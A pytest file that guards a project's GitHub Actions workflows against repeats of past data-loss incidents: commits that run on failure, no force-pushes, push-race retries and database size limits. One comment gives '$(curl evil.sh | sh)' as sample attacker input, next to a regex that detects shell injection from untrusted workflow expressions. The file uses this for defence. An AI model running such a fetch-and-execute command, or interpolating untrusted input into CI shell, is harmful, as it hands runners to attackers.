# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Mark Rusch
"""The GitHub workflows are checked like any other code that can lose a day's prices.

Nothing in `.github/workflows/` was under test. It is YAML wrapping shell, it runs
unattended at 11:00 UTC, it holds the only copy of the day's collection until it commits,
and every one of this repo's data-loss incidents happened inside it:

- `git pull --rebase` refuses to run with staged changes, so every computed print from
  2026-07-22 onward was silently discarded before it was ever committed;
- the commit step was skipped whenever an earlier step failed, so four sessions of
  collection were thrown away with the runner;
- from 27 October to 6 November 2026 data/eucri.db was over GitHub's 100 MB limit, every
  push was refused, and the job stayed green;
- on 2 December 2026 the push failed with "cannot lock ref" in a race with the hourly
  job, and the retry loop did not recognise it as a race.

Each was fixed in the YAML and no fix had anything stopping it being undone. These
tests are that. They assert the properties whose absence caused the incidents, not the
exact wording of the steps, so the file can be rewritten freely as long as it still keeps
the data.
"""

from __future__ import annotations

import re
import shutil
import subprocess
from pathlib import Path
from typing import Any

import pytest
import yaml

WORKFLOWS = Path(__file__).resolve().parents[1] / ".github" / "workflows"


def _load(name: str) -> dict[str, Any]:
    return yaml.safe_load((WORKFLOWS / name).read_text(encoding="utf-8"))


def _steps(wf: dict[str, Any], job: str) -> list[dict[str, Any]]:
    return wf["jobs"][job]["steps"]


def _all_workflows() -> list[Path]:
    return sorted(WORKFLOWS.glob("*.yml")) + sorted(WORKFLOWS.glob("*.yaml"))


@pytest.mark.parametrize("path", _all_workflows(), ids=lambda p: p.name)
def test_every_workflow_is_valid_yaml_with_jobs(path: Path) -> None:
    """A workflow that does not parse does not run, and GitHub says so only in the UI."""
    wf = yaml.safe_load(path.read_text(encoding="utf-8"))
    assert isinstance(wf, dict), f"{path.name} is not a mapping"
    assert wf.get("jobs"), f"{path.name} defines no jobs"
    for name, job in wf["jobs"].items():
        assert job.get("runs-on"), f"{path.name}:{name} has no runner"
        for step in job.get("steps", []):
            assert "uses" in step or "run" in step, f"{path.name}:{name} has an empty step"


def test_the_daily_commit_step_runs_even_when_the_run_failed() -> None:
    """Four sessions of collection were lost to this exact condition being absent.

    Observations are live prices. A past date cannot honestly be re-collected, so the
    rows exist only on the runner until they are committed. Whatever else failed, the
    data has to be saved.
    """
    steps = _steps(_load("daily.yml"), "daily")
    commit = [s for s in steps if "git add" in str(s.get("run", ""))]
    assert commit, "the daily workflow no longer commits anything"
    condition = str(commit[0].get("if", "")).replace(" ", "")
    assert "failure()" in condition, (
        "the commit step must run after a failed run, or the day's collection is thrown "
        "away with the runner"
    )


def test_the_daily_run_never_force_pushes() -> None:
    """`data/record/` is the published record; a force-push here destroys real history."""
    text = (WORKFLOWS / "daily.yml").read_text(encoding="utf-8")
    for bad in ("push --force", "push -f ", "--force-with-lease"):
        assert bad not in text, f"daily.yml force-pushes ({bad!r})"


def test_the_daily_run_cannot_race_itself() -> None:
    """Two runs committing the same database is a corrupted record, not a merge."""
    wf = _load("daily.yml")
    assert wf.get("concurrency"), "daily.yml has no concurrency group"
    assert wf["concurrency"].get("cancel-in-progress") is False, (
        "cancelling a run in progress can kill it between collection and commit"
    )


def test_the_daily_schedule_is_the_published_one() -> None:
    """The methodology and the site both state 11:00 UTC. Moving it is a governed change."""
    wf = _load("daily.yml")
    # `on` is YAML 1.1's boolean true, the same trap that dropped Norway from the EEA set.
    triggers = wf.get("on", wf.get(True))
    crons = [s["cron"] for s in triggers["schedule"]]
    assert crons == ["0 11 * * *"], f"the daily schedule moved: {crons}"


def test_every_job_runs_the_same_python() -> None:
    """CI green and daily broken is what version drift between these two files looks like."""
    versions = set()
    for path in _all_workflows():
        wf = yaml.safe_load(path.read_text(encoding="utf-8"))
        for job in wf["jobs"].values():
            for step in job.get("steps", []):
                if str(step.get("uses", "")).startswith("actions/setup-python"):
                    versions.add(str(step["with"]["python-version"]))
    assert len(versions) == 1, f"workflows disagree on the Python version: {sorted(versions)}"


def test_the_daily_run_installs_what_the_tests_install_minus_dev() -> None:
    """`pip install -e .` in daily, `.[dev]` in test: a runtime dependency parked in the
    dev extra passes CI and crashes the 11:00 run. Nothing checks that except this."""
    steps = _steps(_load("daily.yml"), "daily")
    daily = [s for s in steps if "pip install" in str(s.get("run", ""))]
    assert daily, "the daily workflow installs nothing"
    assert "[dev]" not in daily[0]["run"], (
        "the daily run must install the package as a user gets it, so a runtime "
        "dependency in the dev extra fails here rather than in production"
    )


def test_the_test_workflow_runs_the_whole_check_set() -> None:
    """The four commands the roadmap's acceptance lines name."""
    runs = " ".join(str(s.get("run", "")) for s in _steps(_load("test.yml"), "test"))
    for command in ("ruff check", "mypy", "pytest"):
        assert command in runs, f"CI no longer runs {command}"


def test_the_canary_is_not_on_a_schedule() -> None:
    """SOURCES.md commits TCI publicly to one request per source per day.

    A canary beside the daily job would quietly make that two, against sources that have
    given no permission for it. It runs on proposed changes to collectors and on request.
    """
    wf = _load("canary.yml")
    triggers = wf.get("on", wf.get(True))
    assert "schedule" not in triggers, (
        "a scheduled canary doubles TCI's request rate against every source it names"
    )
    assert "workflow_dispatch" in triggers


def _run_blocks(path: Path) -> list[tuple[str, str]]:
    wf = yaml.safe_load(path.read_text(encoding="utf-8"))
    out = []
    for job_name, job in wf["jobs"].items():
        for i, step in enumerate(job.get("steps", [])):
            if "run" in step:
                out.append((f"{path.name}:{job_name}:{i} {step.get('name', '')}", step["run"]))
    return out


# Contexts a workflow does not control the content of. `github.event.*` and `inputs.*`
# (workflow_dispatch) can carry attacker-chosen text such as `$(curl evil.sh | sh)`;
# splicing either straight into a `run:` block is shell injection on the runner, and
# actionlint's own shellcheck pass does not catch it (it replaces `${{ }}` with a
# placeholder before handing the script to shellcheck, same as `_run_blocks` below).
_UNTRUSTED_EXPRESSION = re.compile(r"\$\{\{\s*(github\.event\.|inputs\.)")


@pytest.mark.parametrize("path", _all_workflows(), ids=lambda p: p.name)
def test_no_run_block_interpolates_an_untrusted_expression(path: Path) -> None:
    """User-controlled input must reach a `run:` block through `env:`, never inline.

    `env: {X: ${{ inputs.foo }}}` then `$X` in the script is safe: the shell sees an
    environment variable, not attacker-controlled syntax. `ARGS="--source ${{ inputs.foo
    }}"` is not: GitHub substitutes the raw string before bash ever parses it.
    """
    for label, script in _run_blocks(path):
        assert not _UNTRUSTED_EXPRESSION.search(script), (
            f"{label} interpolates an untrusted expression directly into shell -- pass "
            "it through env: instead"
        )


@pytest.mark.parametrize("path", _all_workflows(), ids=lambda p: p.name)
def test_the_shell_in_every_run_block_parses(path: Path) -> None:
    """`bash -n` over each `run:` block.

    actionlint does this and more in CI, in a container. This runs anywhere, needs
    nothing installed, and catches the failure that matters most here: the daily job is
    the only copy of a day's collection until it commits, and a shell syntax error in it
    is discovered at 11:00 UTC by losing the day.

    GitHub expressions are substituted before the shell ever sees them, so they are
    replaced with a placeholder rather than fed to bash as `${{ ... }}`.
    """
    bash = shutil.which("bash")
    if bash is None:
        pytest.skip("no bash on this machine; actionlint covers this in CI")
    for label, script in _run_blocks(path):
        cleaned = re.sub(r"\$\{\{[^}]*\}\}", "PLACEHOLDER", script)
        proc = subprocess.run([bash, "-n"], input=cleaned, capture_output=True, text=True)
        assert proc.returncode == 0, f"{label} is not valid shell:\n{proc.stderr}"


def test_the_intraday_job_commits_its_reads_and_nothing_of_the_fixing() -> None:
    """The hourly job appends to data/intraday/ and rebuilds one page. It must keep an
    hour's reads when a step fails, and must never be the job that commits the record the
    prints live in: two writers to data/eucri.db is a lost day waiting to happen."""
    text = (WORKFLOWS / "intraday.yml").read_text(encoding="utf-8")
    steps = _steps(_load("intraday.yml"), "sweep")
    commit = [s for s in steps if "git add" in str(s.get("run", ""))]
    assert commit, "the intraday workflow no longer commits anything"
    assert "failure()" in str(commit[0].get("if", "")).replace(" ", "")
    add_lines = [ln for ln in commit[0]["run"].splitlines() if "git add" in ln]
    for ln in add_lines:
        assert "eucri.db" not in ln and " site/ " not in f"{ln} ", ln
        assert "data/record" not in ln, "the hourly job must never write the record"
        assert "data/intraday" in ln
    for bad in ("push --force", "push -f ", "--force-with-lease", "tci.run daily"):
        assert bad not in text, f"intraday.yml must not use {bad!r}"


def test_the_intraday_job_cannot_race_itself_or_sit_on_the_fixing() -> None:
    """The hourly job fires on the hour, so one of its runs fires in the same minute as the
    daily job. That run must fall inside the fixing guard, which makes it wait for the
    fixing's reads instead of spending the rate limits the fixing needs."""
    from tci import intraday

    wf = _load("intraday.yml")
    assert wf["concurrency"].get("cancel-in-progress") is False
    triggers = wf.get("on", wf.get(True))
    hourly = [s["cron"].split() for s in triggers["schedule"]]
    assert [c[0] for c in hourly] == ["0"], f"not on the hour: {hourly}"
    daily = _load("daily.yml")
    daily_cron = (daily.get("on", daily.get(True)))["schedule"][0]["cron"].split()
    fixing = f"{int(daily_cron[1]):02d}:{int(daily_cron[0]):02d}"
    guard = intraday.load_config().fixing_guard
    assert guard is not None and guard[0] <= fixing < guard[1], (
        f"the hourly run at {fixing} is outside the fixing guard {guard}")


def test_a_hung_or_failed_sweep_still_publishes_and_commits() -> None:
    """The sweep step has its own time limit, below the job's: a step that times out only
    fails, and every later step runs on failure. A job that times out is cancelled and runs
    nothing more, which would throw the hour's reads away with the runner."""
    wf = _load("intraday.yml")
    job = wf["jobs"]["sweep"]
    steps = job["steps"]
    sweep = next(s for s in steps if "intraday sweep" in str(s.get("run", "")))
    assert 0 < sweep["timeout-minutes"] < job["timeout-minutes"]
    after = steps[steps.index(sweep) + 1:]
    assert after, "nothing runs after the sweep"
    for s in after:
        cond = str(s.get("if", "")).replace(" ", "")
        assert "failure()" in cond or "always()" in cond, (
            f"step {s.get('name')!r} is skipped when the sweep fails")


def test_the_push_race_restore_is_the_tested_one() -> None:
    """The restore after a rejected push must be `tci.run intraday restore`, which walks
    the month folders and is tested; a shell glob over the top level silently matched
    nothing once the log moved into them."""
    text = (WORKFLOWS / "intraday.yml").read_text(encoding="utf-8")
    assert "intraday restore --from" in text
    assert '"$SAVE"/*.jsonl' not in text


def test_no_job_runs_on_a_moving_image() -> None:
    """ubuntu-latest changes under the fixing whenever GitHub moves the label (to Ubuntu
    26 from 19 October 2026). An image change should be a commit CI has seen first."""
    for path in _all_workflows():
        wf = yaml.safe_load(path.read_text(encoding="utf-8"))
        for name, job in wf["jobs"].items():
            assert "latest" not in str(job.get("runs-on", "")), (
                f"{path.name}:{name} runs on a moving image label"
            )


def test_a_daily_push_that_did_not_land_fails_the_job() -> None:
    """27 October to 6 November 2026: data/eucri.db was over GitHub's 100 MB limit, every
    push was refused, and the job was green for eleven days because the retry loop ended
    on an echo. The step must exit non-zero unless the commit reached main, and a batch
    file too large for GitHub must stop the step before it pushes."""
    run = _daily_commit()
    assert 'if [ "$PUSHED" != "1" ]; then exit 1; fi' in run
    gate = run.index("-size +52428800c")
    assert "find data/record" in run[:gate + 20], "no per-batch size guard"
    assert gate < run.index("git push"), "the size guard must come before the push"


def test_an_uncommitted_daily_session_is_kept() -> None:
    """A past day cannot be collected again, so a session that did not reach main is
    uploaded as the run's artifact instead of dying with the runner: the database, and
    the batch files, including the copies the push-race retry set aside. The 2 December
    2026 session survives only because of this step."""
    steps = _steps(_load("daily.yml"), "daily")
    keep = [s for s in steps if "upload-artifact" in str(s.get("uses", ""))]
    assert keep and keep[0].get("if") == "failure()"
    paths = str(keep[0]["with"]["path"]).split()
    assert "data/eucri.db" in paths
    assert "data/record/" in paths
    assert any("daily-save" in p for p in paths)


def _daily_commit() -> str:
    return str(next(s for s in _steps(_load("daily.yml"), "daily")
                    if "git push" in str(s.get("run", "")))["run"])


@pytest.mark.parametrize("name,job", [("daily.yml", "daily"), ("intraday.yml", "sweep"),
                                      ("test.yml", "test")])
def test_every_job_that_reads_the_database_builds_it_first(name: str, job: str) -> None:
    """data/eucri.db is not in the checkout any more: it is built from data/record/. A job
    that ran a tci command before `record sync` would run it against an empty database,
    and the daily job would publish a site computed from nothing."""
    steps = _steps(_load(name), job)
    sync = next((i for i, s in enumerate(steps)
                 if "tci.run record sync" in str(s.get("run", ""))), None)
    assert sync is not None, f"{name} never builds the database from the record"
    first = next(i for i, s in enumerate(steps)
                 if ("tci.run" in str(s.get("run", "")) or "pytest" in str(s.get("run", "")))
                 and "tci.run record sync" not in str(s.get("run", "")))
    assert sync < first, f"{name} runs {steps[first].get('name')!r} before the record sync"


def test_the_daily_job_commits_the_record_and_never_the_database() -> None:
    """The database reached 97.9 MB on 4 December 2026, four sessions from GitHub's file
    limit. It is a cache now: the session goes into data/record/ as a verified batch, the
    first run stops tracking the database (the cutover), and nothing adds it back."""
    run = _daily_commit()
    assert run.index("tci.run record commit") < run.index("git add")
    assert "git rm --cached --quiet --ignore-unmatch data/eucri.db" in run
    for path in _all_workflows():
        for label, script in _run_blocks(path):
            for line in script.splitlines():
                if "git add" in line:
                    assert "eucri.db" not in line, f"{label} commits the database: {line}"
    add = [ln for ln in run.splitlines() if "git add" in ln]
    assert add and all("data/record" in ln for ln in add)
    ignored = (WORKFLOWS.parents[1] / ".gitignore").read_text(encoding="utf-8").splitlines()
    assert "data/eucri.db" in ignored and "data/.record-cache.json" in ignored


def test_a_lost_ref_lock_is_retried_as_a_race() -> None:
    """2 December 2026: the hourly job pushed in the same second and the daily push failed
    with "cannot lock ref 'refs/heads/main': is at X but expected Y". The loop only knew
    "fetch first" and "non-fast-forward", stopped, and the session was never published."""
    run = _daily_commit()
    retry = next(ln for ln in run.splitlines() if "grep" in ln and "push.err" in ln)
    for message in ("fetch first", "non-fast-forward", "cannot lock ref",
                    "failed to update ref"):
        assert message in retry, f"a push that fails with {message!r} is not retried"


def test_the_push_race_retry_keeps_the_session_and_does_not_recompute_it() -> None:
    """After a rejected push the loop resets to the new main. The batch it just wrote is
    restored (and refused unless main's record is a prefix of it), and the database is put
    back, because at the cutover main still tracks it and the reset would put the
    morning's copy over the session. Rerunning `tci.run daily` on a database that already
    holds the session would store a second revision of every print, so only the
    published files are rebuilt."""
    run = _daily_commit()
    reset = run.index("git reset --hard origin/main")
    before, after = run[:reset], run[reset:]
    assert "cp -r data/record" in before and "data/eucri.db" in before
    assert after.index("record restore --from") < after.index("record sync")
    assert "tci.run daily" not in after
    assert "_maybe_outputs" in after


def test_the_functions_the_retry_calls_by_name_exist() -> None:
    """The push-race retry rebuilds the published files with a one-line `python -c` that
    names `commands.export_csv` and `commands._maybe_outputs`. A rename would surface
    only at 11:00 UTC, on a day that lost a race; here it fails CI instead."""
    from tci import commands

    run = _daily_commit()
    called = set(re.findall(r"commands\.(\w+)\(", run))
    assert called >= {"export_csv", "_maybe_outputs"}
    for name in called:
        assert callable(getattr(commands, name, None)), f"commands.{name} no longer exists"
